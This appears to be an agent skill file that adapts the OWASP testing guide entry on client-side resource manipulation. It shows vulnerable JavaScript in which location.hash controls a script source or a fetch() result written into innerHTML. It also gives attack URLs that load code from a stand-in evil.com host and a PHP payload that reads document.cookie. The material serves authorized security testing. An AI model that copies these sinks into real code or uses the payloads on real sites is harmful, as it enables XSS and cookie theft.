---
name: client-side-resource-manipulation
description: "Testing for Client-side Resource Manipulation (WSTG-CLNT-06; WSTG 4.2 WSTG-CLNT-06): attack surface, manual and automated testing, response analysis, verification, false positives and remediation. Use during authorized web application security assessments."
---

# Client-side Resource Manipulation

> Part of **[15 Client-side](../SKILL.md)**. Authorized testing only — read the [rules of engagement](../../../CLAUDE.md) first.

## 1. Objective

- Identify sinks with weak input validation.
- Assess the impact of the resource manipulation.

## 2. WSTG References

- **WSTG (latest):** WSTG-CLNT-06 — https://wstg.owasp.org/latest/15-Client-side/06-Client-side_Resource_Manipulation/
- **WSTG 4.2:** WSTG-CLNT-06 — Testing for Client-side Resource Manipulation
- **Checklist:** [master WSTG checklist](../../../checklists/wstg-checklist.md)
- **4.2 ID map:** [dev ↔ 4.2 mapping](../../../references/wstg-4.2-mapping.md)
- **Report template:** [vulnerability finding](../../../templates/finding.md)

## 3. Technical Background

A client-side resource manipulation vulnerability is an input validation flaw. It occurs when an application accepts user-controlled input that specifies the path of a resource such as the source of an iframe, JavaScript, or the target of a `fetch()` or `XMLHttpRequest` call. This vulnerability consists of the ability to control the URLs that link to some resources present in a web page. The impact of this vulnerability varies, and it is usually adopted to conduct XSS attacks. This vulnerability makes it is possible to interfere with the expected application's behavior by causing it to load and render malicious objects.

The following JavaScript code shows a possible vulnerable script in which an attacker is able to control the `location.hash` (source) which reaches the attribute `src` of a script element. This particular case leads to a XSS attack as external JavaScript could be injected.

```html
<script>
    var d=document.createElement("script");
    if(location.hash.slice(1)) {
        d.src = location.hash.slice(1);
    }
    document.body.appendChild(d);
</script>
```

An attacker could target a victim by causing them to visit this URL:

`www.victim.com/#https://evil.com/js.js`

Where `js.js` contains:

```js
alert(document.cookie)
```

This would cause the alert to pop up on the victim's browser.

A more damaging scenario involves the possibility of controlling the URL called in a CORS request. Since CORS allows the target resource to be accessible by the requesting domain through a header-based approach, the attacker may ask the target page to load malicious content from its own website.

Here is an example of a vulnerable page:

```html
<b id="p"></b>
<script>
    fetch(location.hash.slice(1))
        .then(function (response) {
            return response.ok ? response.text() : Promise.reject(response.status);
        })
        .then(function (text) {
            document.getElementById('p').innerHTML = text;
        });
</script>
```

The `location.hash` is controlled by user input and is used for requesting an external resource, which will then be reflected through the construct `innerHTML`. An attacker could ask a victim to visit the following URL:

`www.victim.com/#https://evil.com/html.html`

With the payload handler for `html.html`:

```html
<?php
header('Access-Control-Allow-Origin: https://www.victim.com');
?>
<script>alert(document.cookie);</script>
```

## 4. Attack Surface

- Any data that flows into the DOM, scripts, URLs, storage, messages or cross-origin channels.
- Sources (URL, `postMessage`, storage, referrer) and sinks (`innerHTML`, `eval`, redirects).
- CORS, framing, WebSockets, service workers and browser storage.

## 5. Prerequisites

- A modern browser with DevTools, a proxy, and the ability to craft malicious pages for cross-origin/framing tests.
- Understanding of the app's client-side routing and JS.

## 6. Testing Methodology

1. Confirm scope and authorization (see the rules of engagement).
2. Map the attack surface for this test (§4).
3. Test manually, one variable at a time (§7).
4. Extend coverage with tooling (§8).
5. Verify and remove false positives (§11–12).
6. Assess impact and report with evidence (§15).

## 7. Manual Testing

To manually check for this type of vulnerability, identify whether the application employs inputs without correctly validating them. If so, these inputs are under the control of the user and could be used to specify external resources. Since there are many resources that could be included in the application (such as images, video, objects, CSS, and iframes), the client-side scripts that handle the associated URLs should be investigated for potential issues.

The following table shows possible injection points (sink) that should be checked:

| Resource Type   | Tag/Method                                | Sink   |
| --------------- | ----------------------------------------- | ------ |
| Frame           | iframe                                    | src    |
| Link            | a                                         | href   |
| AJAX Request    | `xhr.open(method, [url], true);` | URL    |
| CSS             | link                                      | href   |
| Image           | img                                       | src    |
| Object          | object                                    | data   |
| Script          | script                                    | src    |

The most interesting ones are those that allow to an attacker to include client-side code (for example JavaScript) that could lead to XSS vulnerabilities.

## 8. Automated Testing

No test-specific tooling is mandated by WSTG. Supporting tools for this area: Browser DevTools, Burp (DOM Invader for DOM XSS), `nuclei`, and manual PoC pages. Always confirm automated results manually.

## 9. Practical Examples

No standalone examples; apply the payloads/requests from Manual Testing to the specific endpoints in scope, using authorized or deliberately vulnerable targets (DVWA, Juice Shop, WebGoat, PortSwigger labs).

## 10. Response Analysis

- Trace the source-to-sink flow in DevTools; a reflected value is only a finding if it reaches a dangerous sink.
- For CORS/framing, read the actual response headers the browser enforces on.

## 11. Vulnerability Verification

- Demonstrate execution/impact in a real browser (alert/benign PoC, or data read cross-origin).
- Keep PoCs benign and self-contained; do not target real users.

## 12. False Positives

- Reflected input that is HTML-encoded or lands in a safe sink is not XSS.
- A permissive CORS header on a resource with no credentials/secrets may be harmless.

## 13. Common Mistakes

- Testing XSS payloads against other users' stored content on production.
- Assuming a sink is dangerous without confirming the framework doesn't sanitize it.

## 14. Remediation

Remove the root cause for this class of issue (validate, encode, authorize or configure correctly as appropriate) and retest. See the WSTG page above and the [OWASP Cheat Sheet Series](https://cheatsheetseries.owasp.org/).

## 15. Reporting

- **Suggested title:** Client-side Resource Manipulation in `<endpoint / parameter>`
- **Severity:** Stored/DOM XSS and cross-origin data theft are typically High; framing/redirects Low-Medium.
- **Evidence:** the request/response or tool output that proves the issue, exact steps to reproduce, affected URLs/parameters, and demonstrated impact.
- **Mappings:** WSTG-CLNT-06 / WSTG 4.2 WSTG-CLNT-06; add CWE and OWASP Top 10 where applicable.
- Use the [vulnerability finding template](../../../templates/finding.md).

## 16. Further Reading

- WSTG page: https://wstg.owasp.org/latest/15-Client-side/06-Client-side_Resource_Manipulation/
